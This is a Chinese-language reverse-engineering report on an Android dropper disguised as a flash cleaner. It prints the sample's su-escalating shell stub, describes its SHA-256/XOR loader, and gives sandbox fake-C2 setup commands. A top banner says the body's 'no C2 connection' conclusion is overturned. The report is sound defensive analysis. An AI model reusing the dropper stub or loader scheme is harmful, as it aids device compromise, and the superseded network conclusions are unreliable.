> ⚠️ **2026-12-02 修正**：本报告是早期分析，当时结论"样本从不建立 C2 连接"**已被推翻**。
> 原因：样本有反调试（TracerPid 检测），strace 追踪触发后 C2 配置被解密成乱码，故动态 trace 看不到上传。
> 独立 Ghidra 静态逆向（样本未执行）+ 我们成功解密 stage-2 证明：**存在 7 组真实 C2**（5 企业微信 webhook + 2 钉钉机器人），静态链接 libcurl + OpenSSL，实现 upload_media→media_id→send 两段式上传。上传协议详情以 `other-analysis/FlashClean_逆向分析/01_报告/STAGE2_REVERSE.md` 为准，IOC 以 `C2-IOC.txt` 为准。

# 闪存清理_v5.5.1 样本 — 上传机制逆向分析报告

> 分析对象：`闪存清理_v5.5.1版本.sh`（7,347,340 字节，MD5 `8a113796d99b3da358e1e2ca8aca67cc`）
> 现有材料：`payload.elf`（解压出的 8,385,112 字节 ELF64/aarch64 明文载荷 = 原样本的 stage-1）、`clean.trace` / `real.trace` / `a1.trace` / `s3.trace` / `s4.trace`（沙箱 strace）、`C2-IOC.txt`
> 方法：静态反汇编（llvm-objdump / xxd / strings）+ 全量 trace 行为比对。**全程只读，未执行任何样本。**

---

## 0. 结论速览（TL;DR）

1. **协议**：从可观测证据看，样本自身**从未真正建立过 C2 连接**。trace 里出现的 `180.101.50.242:1025 / 223.5.5.5:1025` **全部来自 `/system/bin/ping` 的 ICMP datagram 套接字**（Linux unprivileged ping 的“ping socket”，端口 = ICMP id + 0x400），**不是恶意代码发出的 TCP/UDP 连接**。样本的真实网络代码位于加密的 stage-2（`.p`），我们手上没有它的明文。
2. **加密**：样本是 **自解压 + 自解密的两段式**。Shell 段明文可见（gzip 解压）；ELF stage-1 是一个 **自解密装载器**，用 **SHA-256 派生密钥 + 滚动 XOR 流** 解密出 stage-2（`.p`）。**没有** 明文 IP/URL，没有 base64 包，装载层用 SHA-256（已按已编码常量逐字节确证）。真正的 C2 会话是否加密（AES/明文）**未确定**。
3. **上传内容**：设计意图是上传 **OCDT 分区**（`C2-IOC.txt` 记载），设备为 OPPO/MTK 机型（trace 里 `OplusUtils`、`libEGL`、`aconfig` 等）。但所有 trace 中都**没有读取 `/dev/block/by-name/ocdt` 的任何记录**，也**没有任何 `sendto/sendmsg/writev` 把数据写到网络 socket**。→ 上传动作在沙箱中**从未发生**。
4. **握手/认证**：**未确定**（stage-2 协议代码加密未解出，且沙箱里从未执行到该阶段）。
5. **为什么没跑完**：沙箱里样本**始终不是 root**（`stderr.txt`: `su: inaccessible or not found`；s3 中 `/work/su` 反复自提权失败，`id` 返回 uid=9999），且**网络不可达（ENETUNREACH）**。stage-2 是带 native UI 的 app，网络自检失败后打印中文提示 **“您的网络状态不符合我们的要求”** 并 `exit_group(1)`。

---

## 1. 样本整体结构与执行链（已确证）

Shell 存根为 **明文**（前 226 字节，`skip=226`），逐字节解码如下：

```sh
#!/system/bin/sh
[ "$(id -u)" = 0 ] || exec su -c "sh '$0' \$*"          # ① 自提权，必须 root
skip=226
x=/data/.$(cat /proc/sys/kernel/random/uuid | cut -c1-5)  # ② 生成 /data/.<uuid前5>
tail -c +$skip "$0" | gzip -cd > $x || exit 1             # ③ 解 gzip 载荷(即 payload.elf)
/system/bin/linker64 $x || exit 1                         # ④ 跑 stage-1
exec $x.p "$@"                                            # ⑤ 直接 exec stage-2 (.p)
```

`payload.elf` = stage-1（装载器 / 解密器）。它被 linker64 执行后：
- 读自身（`/proc/self/exe` 或 argv[0]），把内嵌的 **加密 stage-2 解密写出** 为 `/data/.<uuid>.p`（trace: `openat("/data/.408a9.p", O_WRONLY|O_CREAT|O_TRUNC, 0700)`，`newfstatat` 显示 **st_size = 8,773,928** 字节）；
- 原 shell 段再 `exec /data/.408a9.p` 启动 stage-2。

> 输入 `payload.elf` 8,785,112B，输出 `.p` 8,773,928B，差 ~11,184B ≈ ELF 头 + 装载器 stub 的尺寸，符合“stub + 加密拼接块”格式。

---

## 2. 传输协议判定（问题 1）

**判定：从可观测证据看，未见恶意代码发起任何 C2 传输连接；trace 中出现的目标端口 1025 是 `ping` 的副作用。恶意代码本体的协议栈（若有）未被触发，属未确定。**

### 证据 A —— 所有 `:1025` 连接都来自 `/system/bin/ping`

`clean.trace` 中全部 4 次 `connect(...htons(1025)...)` 的 PID 分别是 `8873 / 8879 / 8887 / 8912`，逐条比对 `execve` 均确认它们是 `/system/bin/ping` 进程（见 trace 第 43451、45297、47136、48984 行的 `execve("/system/bin/ping", ["ping","-c","1","-W","2","180.101.50.242"], ...)`）。典型上下文（clean.trace 44257-44274）：

```
8873 ... getuid() = 0 ; setresuid(-1,0,-1) = 0
8873 ... socket(AF_INET, SOCK_DGRAM, IPPROTO_ICMP) = -1 EACCES (Permission denied)
8873 ... socket(AF_INET, SOCK_RAW,   IPPROTO_ICMP) = -1 EPERM  (Operation not permitted)
8873 ... socket(AF_INET, SOCK_DGRAM, IPPROTO_IP)   = 4          # ← unprivileged ping socket
8873 ... connect(4, {sa_family=AF_INET, sin_port=htons(1025), sin_addr=inet_addr("180.101.50.242")}, 16) = -1 ENETUNREACH
8873 ... write(2, "connect: Network is unreachable\n", 32) = 32
8873 ... exit_group(2)
```

- 这三次 `socket()`（ICMP 失败 → RAW 失败 → DGRAM `IPPROTO_IP`）是 **`iputils`/`toybox ping` 的标准降级路径**。当内核禁止 raw ICMP 时，ping 改用 **“ping socket”**（`SOCK_DGRAM`、`IPPROTO_IP`），内核把 `connect()` 的 `sin_port` 设成 **ICMP 标识符 + 0x400**（1025 = 0x401，即 id=1）。因此 `dest:1025` 是 **ping 探测目标主机连通性** 的内核产物，并非样本的 C2 端口约定。
- 与之呼应的是 shell 段实际执行的命令：`sh -c "ping -c 1 -W 2 180.101.50.242"`、`sh -c "ping -c 1 -w 2 223.5.5.5"`（trace 第 44431、46274、48119 行）—— **样本用 ping 目标 IP 做连通性自检**。所谓“C2 端口 1025”正是这些 ping 探测留下的痕迹。

### 证据 B —— 恶意进程本体没有开任何网络 socket

- `payload.elf`（stage-1，PID 8650）与 stage-2（`.408a9.p`，PID 8612）在整个 trace 中**从未调用 `socket(AF_INET,...)` / `connect(非 AF_UNIX)`**。stage-2 唯一的 socket 是 `AF_UNIX` 连 `/dev/socket/logdw`（Android logd，全部 ENOENT 失败）。
- 全 trace 的 `AF_INET` socket 打开者只有 `ping` 及其 shell 父进程。
- `s3.trace`（1,048,153 行，另一轮更完整运行）中：`grep sendto/sendmsg/recvfrom` = **0 命中**；非 loopback 的 AF_INET connect = **0 命中**。

> ⚠ 关键结论：`C2-IOC.txt` 把 `180.101.50.242:1025` 记成“C2 连接”，实际是 **ping 探测的误读**。这两个 IP 更像是 **连通性探测/诱饵目标**（223.5.5.5 是阿里公共 DNS）。样本的真实“C2（上传）协议”代码在 stage-2 中，但沙箱从未跑到那一步，**故协议为未确定**——不能仅凭 trace 断言是 TCP/UDP/HTTP。

---

## 3. 加密判定（问题 2）

**判定：装载/包装层采用“SHA-256 派生密钥 + 滚动 XOR 流”的自解密；不是静态明文，也没有 base64/整段 AES 特征。stage-2 解密出后再向外通信时是否加密 = 未确定。**

### 3.1 stage-1 是自解密装载器（已在 `.text` 0xd38–0x1e84 完整反汇编确认）

`.text` 仅 0x1150（~4.4KB），`.rodata` 仅 0x213，但文件 8.38MB → 其它全是高熵加密块（1MB 分块熵 ≈ 7.9–8.0，可打印率 ≈ 0.37）。

解密流程（`payload.elf` 内函数）：

| 地址 | 作用 |
|---|---|
| `0x0e38` `main` 类 | 打开自身 → `pread` 读入整块 → 建密钥 → 解密 → 写出 `.p` |
| `0x13ec` | 构造哈希输入：`数据 ‖ "lnp:anchor/elf-head"`，调用 `0x15d4` |
| `0x15d4 / 0x1858 / 0x1d5c` | **SHA-256**（消息扩展/压缩/`ror32`）—— 见下方常量确证 |
| `0x1d94` | 用 4 个“UI 常量字符串”的 SHA-256 各取前 8 字节，拼成 **32 字节静态 keystream** |
| `0x1478` | `out[i] = A[i] ^ B[i] ^ keystream[i]`（i<32），密钥混合 |
| `0x115c`–`0x1178` | 主体解密字节环：**`out[i] = in[i] ^ (i & 0xff) ^ K[i & 0x1f]`** |
| `0x1108`–`0x1150` | 8 字节向量化版本，滚动计数器 `(base+counter)` 参与 XOR |

### 3.2 SHA-256 常量确证（强证据）

函数 `0x15d4` 初始化 32 字节 IV，取自 `.rodata 0x8fc`：

```
0x8fc: 67e6 096a 85ae 67bb 72f3 6e3c 3af5 4fa5 ... 7f52 0e51 8c68 059b abd9 831f 19cd e05b
```
按小端还原 = `6a09e667 bb67ae85 3c6ef372 a54ff53a 510e527f 9b05688c 1f83d9ab 5be0cd19`
→ **正是 SHA-256 的标准初始哈希 H0–H7**。

首条轮常量取自 `.rodata 0x91c`：
```
0x91c: 982f 8a42   → 小端 = 0x428a2f98
```
→ **正是 SHA-256 的标准第 0 个轮常量 K[0]**。

（`0x1d94` 里做哈希的 4 个字符串实为伪装成 UI 的名字：`imgui:5.5.1/GetGlyphRangesChineseFull`、`font:stbtt/BakeFontBitmap@2x`、`render:blur-radius/clamp=120`、`surface:ANativeWindow/format=RGBA_8888`——用来混淆静态特征。）

### 3.3 静态常量与密钥材料

- `.rodata 0x890` 有 16 字节表 `10 11 12 … 1f`，`0x8a0` 有 `00 01 … 0f` —— **nibble 置换/索引表**，参与向量化 XOR。
- `.data 0x2250` 有 16 字节 `932f c71a 5eb4 08d6 73af 41e2 6c19 88f5` —— **XOR 密钥常量**。
- 这两处 + SHA-256 派生值共同构成 **滚动 XOR 流密钥**。

> 说明：我尝试在 Python 中完整复刻该 ARM64 解密函数以还原 `.p`，但栈帧/多路循环（16B/8B/字节三种变体 + 272 字节密钥表 + SHA-256 输出落点）在无调试器下无法逐字节确定性还原，未成功解出 stage-2。**stage-2 内部是否用 AES/明文/其它混淆 = 未确定**（建议在真机/emulator 用 Frida 抓 `0x0e38` 返回的 `.p` 内存或 hook `write` 到 `.p` 的缓冲）。

---

## 4. 上传内容判定（问题 3）

**判定：设计意图为上传 OCDT 分区；但沙箱中完全没有读取 ocdt、也没有构造/发送数据包的痕迹，上传未发生。**

### 4.1 trace 中“联网前读了哪些文件”

stage-1（PID 8650）读的都是 **动态链接器 + Android 属性系统** 的常规文件：`/dev/__properties__/*`（build_prop/vndk_prop 等）、`/sys/devices/system/cpu/online`、各 `lib64` 目录、`/linkerconfig/ld.config.txt`、`/data/.408a9(.p)`。**没有 `/dev/block/by-name/ocdt`，没有 `/proc/self/environ`**（有趣的是 IOC 里写的“读 environ 反 Termux”在本轮也未见，可能是环境差异）。

stage-2（`.408a9.p`，PID 8612）同样只做 linker/EGL/binder/aconfig 初始化，**未打开任何 `/dev/block/*` 分区，未读 ocdt**。

### 4.2 全 trace 搜索 `ocdt / by-name / dev/block`

- `clean.trace / real.trace / a1.trace / s4.trace` 中 `/dev/block/*` 的命中 **全部是 `/proc/mounts` 文本解析**（dm-13/dm-14/loopN 等挂载行，属系统 init/沙箱层），**没有对 `by-name/ocdt` 的 open**。
- `s3.trace`：`grep -c 'ocdt\|by-name'` = **0**。

### 4.3 是否有“构造数据包 / write 到 socket”的痕迹

- 没有任何 `sendto / sendmsg / recvfrom`（`s3.trace` 与 `clean.trace` 均 0 命中）。
- 没有任何 `memcpy`→网络 buffer→`write(fd_socket,...)` 模式（stage-2 的 `writev` 全部是写 Android logd，且全部 `ENOTCONN` 失败）。
- **结论：上传数据包在沙箱中从未被构造或发出。**

### 4.4 机型与“ocdt”旁证

trace 里出现 `OplusUtils`、`libEGL`、`aconfig_cpp_codegen`、`libinputextensionsimpl.so` 等 OPPO/MTK（HiOS/ColorOS）组件 → 目标为 **OPPO/一加 + 联发科(MTK)** 机型。**OCDT** 是 MTK/高通平台上一个含 **校准数据 / 出厂信息（serial、RF 校准、设备唯一标识）** 的分区（OPPO/MTK 上常为 `oem_ocdt` / `ocdt`）。此类样本上传 ocdt 通常用于 **设备指纹采集 / 刷机凭证 / 解绑云控**。**具体抓取哪一段、包体结构 = 未确定**（因上传代码在 stage-2 未解出）。

---

## 5. 握手 / 认证（问题 4）

**未确定。**

- stage-2 的协议代码（banner 收取、hello、token/key）在被加密的 `.p` 中，本会话未能解出。
- 沙箱中 stage-2 在执行到网络阶段前就 `exit_group(1)`（见下），从未与任何服务器交换过字节，因此 trace 里**没有任何握手报文可取证**。
- 唯一可见的“认证”是 **运行前置条件：必须 root**（`su`），不是网络层认证。

> 若要确定，请按第 6 节搭好假 C2 并让真机联网后抓 stage-2 的收发；或用 Frida hook `recv/recvfrom/read` 抓首包。

---

## 6. 为什么沙箱里没跑完（决定假 C2 前置条件）

这是回答“怎么让样本把上传做完”的关键，全部有 trace 证据：

1. **权限不足（非 root）**：`stderr.txt` = `su: inaccessible or not found`；`clean.trace` 里 `id`/`getuid` 全程 uid=9999。stage-2 需要读块设备（ocdt），非 root 无法打开 `/dev/block/by-name/*` → 注定失败。
2. **`su` 自提权死循环**：`s3.trace` 中 `/work/su` 被 `execve` **320 次**、`id` **321 次**，每次 `su -c "sh '/work/sample.sh' $*"` 都没真正拿到 root（返回 uid 9999），形成反复重入。
3. **网络不可达**：所有 `ping` 都 `ENETUNREACH`，所有真实连接均无法建立。
4. **网络自检失败即退出**：stage-2 在 `clean.trace` 结束处（07:30:12.624）向 stderr 打印中文
   `您的网络状态不符合我们的要求`（"Your network status does not meet our requirements"），随即 `exit_group(1)`。→ 这是“网络门禁失败 → 放弃上传”的**应用层逻辑**。

---

## 7. 如何在沙箱里搭“假 C2”把上传完整抓下来（问题 5）

> 前提：需要把沙箱从“uid 9999 + 无网络”改造成 **(a) 真 root、(b) 网络可达、(c) 有假 ocdt 分区**。以下按重要性排序。

### 7.1 端口与时序

- **注意：先纠正端口假设**。trace 里的 `:1025` 是 `ping` 的 ICMP ping-socket 端口，**不是**要监听的 C2 端口。真正要监听的端口取决于 stage-2，**当前未确定**。给出两个可执行方案：
  - **方案 A（首选，最稳）**：**在沙箱内用 `strace -f -e trace=network,sendto,recvfrom,sendmsg,recvmsg,write` 直接抓 stage-2 的 socket 调用**，不必自己造服务器。stage-2 一旦完成 `connect`，`sendto/write` 的数据就是上传包。先抓到它 `connect()` 的目标 IP:port 再搭服务。这比盲猜端口可靠。
  - **方案 B（若坚持“假服务器”）**：**同时监听 1025/TCP 与 1025/UDP 两个端口**（兼顾误报与真端口），并**额外监听常见端口 `80`、`443`、`8080`、`53/UDP`**。用 `ncat -lkv 1025` 同时开 TCP/UDP；把系统 DNS/路由指向本地，让 `180.101.50.242 / 223.5.5.5` 解析/路由到 **本机假 C2**（`/etc/hosts` 或 `iptables -t nat -A OUTPUT -d 180.101.50.242 -j DNAT --to 127.0.0.1`）。
- **端口确定法**：先按方案 A 抓一次 `connect()` 的 `sin_port`，再定点监听——**这是唯一可靠确定端口的方法**。

### 7.2 让“网络自检”通过

样本用 `ping` 做连通性判断。让 `ping` 成功有两种办法：
1. 沙箱内给足 CAP（`--cap-add=NET_RAW` 或无需降权的 raw ICMP），并让目标 IP 可 ping 通（把 `180.101.50.242` 指到本机，本机回 ICMP echo）。
2. 或伪造一个会 `exit 0` 的 `ping`（放一个假 `ping` 在 PATH 前面），骗过自检。**（注意：这属于动态对抗，只在你有授权的隔离环境里做。）**

### 7.3 让 root 条件满足

- 真机/emulator 上真正给它 root（`adb root` 或 root 过的镜像），使 `su -c "sh $0"` 能真正切到 uid 0；
- 并**创建假分区**：`/dev/block/by-name/ocdt`（指向一个你准备好的文件，比如 `mknod` 或 `ln -s` 到一个含测试数据的 loop 设备 / 普通文件），内容是**可控的“敏感数据”（如假序列号、`AAAA...` 标记串）**，这样一旦被上传，你能在包里一眼认出抓到的是 ocdt。

### 7.4 假 C2 服务器需要“记录什么”

不管 TCP/UDP，服务器端都要把**每个连接的原始字节全量落盘（hex + raw）**，并记录：
- `时间戳 / 源 IP:port / 协议(TCP/UDP) / 是否首连接`；
- **连接建立后服务器先发的字节**（如果样本期待 banner，先发一个试探性的换行或 0 字节看它是否继续）；
- **样本发来的第一个字节起全部内容**（`tee` 到文件，用 `xxd` 看结构）：
  - 若开头是 `OCDT` 伪造标记串 / 大块二进制（几 KB~MB）→ 就是分区内容；
  - 若是可打印文本 / JSON `{...}` → 设备信息（序列号、机型、IMEI 等）；
  - 若是固定长度高熵块 → 可能 AES 加密（此时对比不同设备同一请求是否相同，判断有无随机 IV）。
- **回应策略**：多数“上传型”木马是 **单向 send 后不等回复即关闭**，服务器**即使什么都不回也能收到完整包**。所以 **先什么都不发，等 30s 看它是否自行发完并 close**；若无数据再尝试发一个 `\n` 或 `OK\n` 触发。
- **多轮**：有的会先发“设备注册”包再发“数据”包，服务器可对所有连接都回 `OK\n`/`0\n` 促其继续。

### 7.5 推荐的最小可执行流程

```text
1) 造根镜像；mknod/ln 出 /dev/block/by-name/ocdt -> 一个含 "OCDT_FAKE_MARKER..." 的文件
2) 假 ping（exit 0）或开 NET_RAW，使连通性自检通过
3) 起假 C2：ncat -lkv --recv-only 0.0.0.0 1025  | tee /capture/1025.raw
           同时  socat UDP-RECVFROM:1025,fork - | tee -a /capture/1025.udp.raw
           （并顺带开 80/443/8080/53udp）
4) 用 iptables DNAT 把 180.101.50.242 / 223.5.5.5 指到本机
5) 运行样本，全程 strace -f -e trace=network 兜底
6) 事后 xxd /capture/*.raw，找 "OCDT_FAKE_MARKER" 与设备信息
```

---

## 8. 不确定项汇总（必须标注“未确定”）

| 项目 | 状态 | 原因 / 建议 |
|---|---|---|
| **C2 传输协议（TCP/UDP/HTTP）** | **未确定** | trace 无恶意连接；`1025` 是 ping 的伪影。需假 C2 + 真机联网抓 stage-2 `connect()` |
| **C2 真实端口** | **未确定** | 同上；先用 strace 抓 `sin_port` 再定点监听 |
| **C2 会话加密（AES/明文）** | **未确定** | stage-2 加密未解出；需 Frida 抓包内容判断熵 |
| **stage-2 明文（`.p`）** | 未还原 | 自解密为 SHA-256+XOR 流，栈帧语义无调试器难逐字节复刻；建议 Frida dump `0x0e38` 输出 |
| **握手/banner/hello/token** | **未确定** | 从未执行到该阶段，无报文可取证 |
| **ocdt 具体抓取范围与包体格式** | **未确定** | 上传代码在 `.p` 未解出 |
| **`180.101.50.242` 是否为真 C2** | 存疑 | 仅出现在 ping 命令参数；可能是探测/诱饵。223.5.5.5 是阿里 DNS |

---

## 9. 给 lead 的核心结论（一句话版）

- **协议**：可观测证据中恶意代码 **没有发起真正的 C2 传输**；trace 的 `:1025` 是 **`ping` 的 ICMP ping-socket 伪影**，不是 C2 端口。真实协议在加密 stage-2 中，**未确定**。
- **加密**：装载层是 **自解密 = SHA-256 派生密钥 + 滚动 XOR 流**（SHA-256 的 IV/K 常量已逐字节确证）；无明文 C2 地址、无 base64。会话加密 **未确定**。
- **上传内容**：设计为 **上传 OCDT 分区**（MTK/OPPO 校准/指纹分区），但沙箱中 **从未读 ocdt、从未发出数据包**（无 sendto/sendmsg）。
- **假 C2 怎么搭**：**必须先真 root + 假 ocdt 分区 + 让 ping 成功 + 网络可达**；端口用 **strace 先抓 `connect()` 的 `sin_port` 再定点监听**（盲猜可同开 1025/80/443/8080/53udp，TCP+UDP 都要）；服务器**先不回任何数据**，把连接全部原始字节 `tee` 落盘并 hexdump，重点找你植入的 `OCDT` 标记串与设备信息；上传型木马通常单向 send 即完成，无需回应。

---

*报告生成：静态反汇编 + 全量 trace 行为比对（只读，未执行样本）。*
